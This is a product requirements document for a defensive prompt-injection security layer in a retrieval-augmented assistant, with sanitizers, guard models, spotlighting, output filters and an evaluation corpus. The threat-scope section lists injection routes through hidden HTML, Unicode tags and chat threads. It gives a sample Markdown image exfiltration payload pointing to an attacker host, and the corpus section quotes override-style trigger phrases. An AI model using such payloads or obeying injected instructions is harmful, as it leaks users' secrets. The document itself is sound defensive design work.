# PRD — RAG-Brain v2: Self-Hardening RAG Prompt Injection Security

## 1. Objective
Upgrade `RAG-Brain` from static RAG to **Self-Hardening RAG** with:
1. Toggleable runtime defense-in-depth (`L1`–`L4` + 4 `RAG_Techniques` patterns) in Vercel-safe TypeScript.
2. Offline clean-room `Harness²` Propose–Probe–Compose (`PPC`) optimizer auto-tuning `src/security/security-harness.json` against adversarial + hard-benign benchmarks.

## 2. Threat Scope (OWASP LLM Top 10 2026)
- `LLM01` Prompt Injection: Confluence hidden HTML->MD (`display:none`, comments), Slack thread-piggyback, Notion Unicode tag/zero-width chars (`U+E0000`–`U+E007F`), split-chunk boundary payloads, multi-turn `history`/HyDE hijack.
- `LLM02` / `LLM08` Info & Hidden Context Disclosure: System prompt + canary token extraction.
- `LLM09` Vector & Embedding Weaknesses: BM25 keyword stuffing + Cohere cross-encoder rank hijacking.
- `LLM10` Improper Output Handling: Streaming Markdown image exfiltration (`![x](https://attacker.invalid/?d=SECRET)`) and unapproved external links.

## 3. Functional Requirements

### A. Runtime Defense Stack (`src/security/*`, driven by `security-harness.json`)
- **L1 Ingestion & Input Sanitizer (`sanitizer.ts`):** Strip `<script>`, `<style>`, `display:none`/`opacity:0`/`font-size:0`, HTML comments pre-Turndown; strip zero-width (`U+200B`–`U+200D`, `U+FEFF`) & Unicode tag chars (`U+E0000`–`U+E007F`); normalize homoglyphs.
- **L2 Prompt Guard + CRAG (`crag-grader.ts`):** Score query + Top-6 chunks via Groq `meta-llama/llama-prompt-guard-2-86m` (`<=450`-tok sliding window) + relevance check. Quarantine failing chunks; return safe refusal if `0` safe chunks remain.
- **L3 Contextual Compression + Spotlighting (`compressor.ts`, `spotlight.ts`):** Extract query-relevant factual sentences (drop imperative directives); wrap surviving chunks in per-request 128-bit crypto nonce (`<untrusted_doc_{NONCE}>`) + Spotlighting datamarking (`arXiv:2403.14720`).
- **L4 Streaming Output Guard + Reliable RAG (`output-guard.ts`):** Wrap `streamText` with small sliding buffer blocking external Markdown images/unapproved URLs mid-stream, canary leaks, and out-of-bounds `[n]` citations.
- **Explainable Retrieval & Observability:** Emit `security-guard` span in `src/lib/langfuse.ts` (`flags`, `prompt_guard_scores[]`, `quarantined_chunk_ids[]`, `output_violations[]`, `security_latency_ms`). Surface chunk scores/verdicts in env-gated `SecurityInspector.tsx`.

### B. Isolated Attack Corpus & Eval (`scripts/ingest-adversarial.ts`, `scripts/security-eval.ts`)
- **60-case stratified dataset (`eval/fixtures/security-dataset.json`):**
  - `45` attacks across 6 categories (direct canary leak, Confluence HTML->MD, Slack thread hijack, Markdown exfil, split-chunk/Unicode, multi-turn/HyDE).
  - `15` **hard-benign** docs with trigger words ("override previous policy", "ignore earlier draft") to measure False Positive Rate (`FPR`).
  - Split: `20` PPC-dev (`14` attack / `6` hard-benign) + `40` held-out.
- **Quota-safe runner:** Cache retrieved chunks (`eval/benchmarks/retrieval-cache.json`); deterministic graders first; honor `retry-after` / `x-ratelimit-remaining-tokens`; JSONL checkpoint per case.

### C. Clean-Room Harness² PPC Optimizer (`scripts/harness-ppc.ts`)
- Loop (`--mode sequential --k 3`):
  1. Run current harness `H` on failure slice -> trace `e0`.
  2. **Propose:** Generate `2` candidate JSON diffs (`invariant` + `domain-specific`) via Gemini Free / Ollama using `e0` + `harness/EXPERIENCE.md`.
  3. **Probe:** Replay cached chunks; compute contrastive `ΔASR`, `ΔFPR`, `ΔUtility`, `ΔLatency`.
  4. **Compose:** Merge only evidence-backed improvements into `H'`; log causal lesson to `harness/EXPERIENCE.md` + snapshot in `harness/library/`.

## 4. Acceptance Criteria (README Benchmark Deliverables)
- Metrics table comparing `H0` (Baseline), `H1` (Static L1–L4), `H'` (`k=1..3` PPC), and `5` Adaptive Bypasses:
  `Config | RVR (%) | ASR | Retrieved | End-to-End ASR | Hard-Benign FPR | Utility | Added Latency (p50/p95)`.
- Stage B check (`20` cases): Naive Dense vs Full Pipeline (Hybrid + HyDE + Cohere) `RVR` comparison.
- `npx tsc --noEmit` and `npm run lint` pass with zero errors.